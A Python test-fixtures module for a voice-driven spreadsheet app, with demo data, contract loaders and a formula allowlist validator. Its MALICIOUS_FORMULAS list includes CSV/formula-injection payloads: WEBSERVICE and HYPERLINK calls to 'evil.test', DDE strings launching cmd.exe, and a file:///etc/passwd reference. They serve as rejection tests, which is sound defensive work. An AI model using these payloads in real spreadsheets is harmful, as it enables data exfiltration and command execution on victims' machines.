"""Fixtures compartidos y utilidades defensivas para la suite tests/.

Evita duplicar datos de demo, cargadores de contrato y validadores de seguridad
entre los módulos de prueba (regla 5 de docs/arquitectura.md).
"""
import importlib
import importlib.util
import json
import pathlib
import re

REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent
CONTRACTS_DIR = REPO_ROOT / "contracts"

# Datos ficticios acordados en docs/documento-maestro.md §6 y contracts/ejemplos-v1.json
DEMO_WORKBOOK_DATA = {
    "Ventas": [
        ("Sucursal", "Importe"),
        ("Centro", 120),
        ("Norte", 90),
    ],
    "Presupuesto": [
        ("Sucursal", "Meta"),
        ("Centro", 100),
        ("Norte", 80),
    ],
}

DEMO_EXPECTED = {
    "centro_ventas": 120,
    "centro_meta_inicial": 100,
    "centro_desviacion_inicial": 20,
    "centro_meta_corregida": 110,
    "centro_desviacion_corregida": 10,
    "norte_ventas": 90,
    "norte_meta": 80,
    "norte_desviacion": 10,
}

MAX_TEXT_LEN = 2000
MAX_FORMULA_LEN = 500
MAX_COL_INDEX = 26      # A..Z para límites seguros de la demo (anti-DoS)
MAX_ROW_INDEX = 1000    # Máximo de filas aceptadas en la demo (anti-DoS)

ALLOWED_FORMULA_FUNCS = {
    "SUM", "AVERAGE", "IF", "VLOOKUP", "MAX", "MIN", "COUNT",
}

CELL_RE = re.compile(r"^([A-Z]{1,3})([1-9][0-9]{0,6})$")
FUNC_CALL_RE = re.compile(r"([A-Z_][A-Z0-9_.]*)\s*\(")

# Vectores maliciosos que deben rechazarse en set_formula (ver docs/seguridad.md SEG-001)
MALICIOUS_FORMULAS = [
    '=HYPERLINK("http://evil.test","click")',
    '=HYPERLINK ("http://evil.test","click")',
    '=WEBSERVICE("http://evil.test/leak")',
    '=IMPORTXML("http://evil.test","//a")',
    "=cmd|'/C calc'!A0",
    "=MSEXCEL|'\\..\\Windows\\System32\\cmd.exe /c calc'!''",
    "='[otro.xlsx]Ventas'!B2",
    "='file:///etc/passwd'#$Hoja1.A1",
    "=SUM('http://evil.test/a.xlsx'!A1:A3)",
    "=SUM(A1:A2)\n=cmd|'calc'!A0",
    "=" + "1+" * 260 + "1",  # > 500 caracteres
    "SUM(A1:A3)",            # sin '=' inicial
]

# Payloads de dictado que SIEMPRE deben guardarse como texto literal
LITERAL_DICTATION_PAYLOADS = [
    "=SUMA(A1:A3)",
    "=2+2",
    "=cmd|'/C calc'!A0",
    "borra todo",
    "exporta el archivo",
    "+1+1",
    "@SUM(A1:A2)",
]


def col_to_index(col: str) -> int:
    """Convierte letras de columna Excel (A=1, Z=26, AA=27...) a entero."""
    total = 0
    for ch in col:
        total = total * 26 + (ord(ch) - ord("A") + 1)
    return total


def is_valid_cell(cell: str, max_col: int = MAX_COL_INDEX, max_row: int = MAX_ROW_INDEX) -> bool:
    """Valida coordenada A1 estricta dentro de límites seguros (rechaza ZZ99999, A0, rutas)."""
    if not isinstance(cell, str):
        return False
    m = CELL_RE.match(cell)
    if not m:
        return False
    col_str, row_str = m.groups()
    return col_to_index(col_str) <= max_col and int(row_str) <= max_row


def is_safe_formula(formula: str) -> bool:
    """Validador defensivo de referencia para fórmulas permitidas (SEG-001)."""
    if not isinstance(formula, str):
        return False
    if not formula.startswith("=") or len(formula) > MAX_FORMULA_LEN:
        return False
    # Bloquear DDE (|), libros externos ([ ]), rutas/URLs y caracteres de control
    forbidden_tokens = ("|", "[", "]", "://", "\\\\", "\r", "\n", "\t", "\x00")
    if any(tok in formula for tok in forbidden_tokens):
        return False
    # Bloquear barras invertidas simples (rutas Windows / UNC)
    if "\\" in formula:
        return False
    funcs = set(FUNC_CALL_RE.findall(formula.upper()))
    return funcs <= ALLOWED_FORMULA_FUNCS


def find_contract_examples_path() -> pathlib.Path:
    """Soporta ejemplos-v1.json (v1.1) y examples.json (main inicial)."""
    for name in ("ejemplos-v1.json", "examples.json"):
        path = CONTRACTS_DIR / name
        if path.exists():
            return path
    raise FileNotFoundError("No se encontró ejemplos-v1.json ni examples.json en contracts/")


def load_contract_examples() -> list:
    """Carga los escenarios oficiales del contrato JSON v1."""
    path = find_contract_examples_path()
    return json.loads(path.read_text(encoding="utf-8"))


def load_contract_checker():
    """Importa dinámicamente contracts/check_examples.py sin alterar sys.path."""
    checker_path = CONTRACTS_DIR / "check_examples.py"
    spec = importlib.util.spec_from_file_location("contracts_check_examples", checker_path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def try_import(module_path: str):
    """Intenta importar un módulo del backend; devuelve None si aún no existe."""
    try:
        return importlib.import_module(module_path)
    except ModuleNotFoundError:
        return None


def make_command_request(
    *,
    request_id: str = "cmd-test-001",
    session_id: str = "ses-demo-test",
    expected_revision: int = 0,
    mode: str = "command",
    transcript: str = "Cambia la meta de Centro a ciento diez",
    schema_version: int = 1,
) -> dict:
    """Construye un payload válido para POST /api/commands según contrato v1."""
    return {
        "schema_version": schema_version,
        "request_id": request_id,
        "session_id": session_id,
        "expected_revision": expected_revision,
        "mode": mode,
        "transcript": transcript,
    }
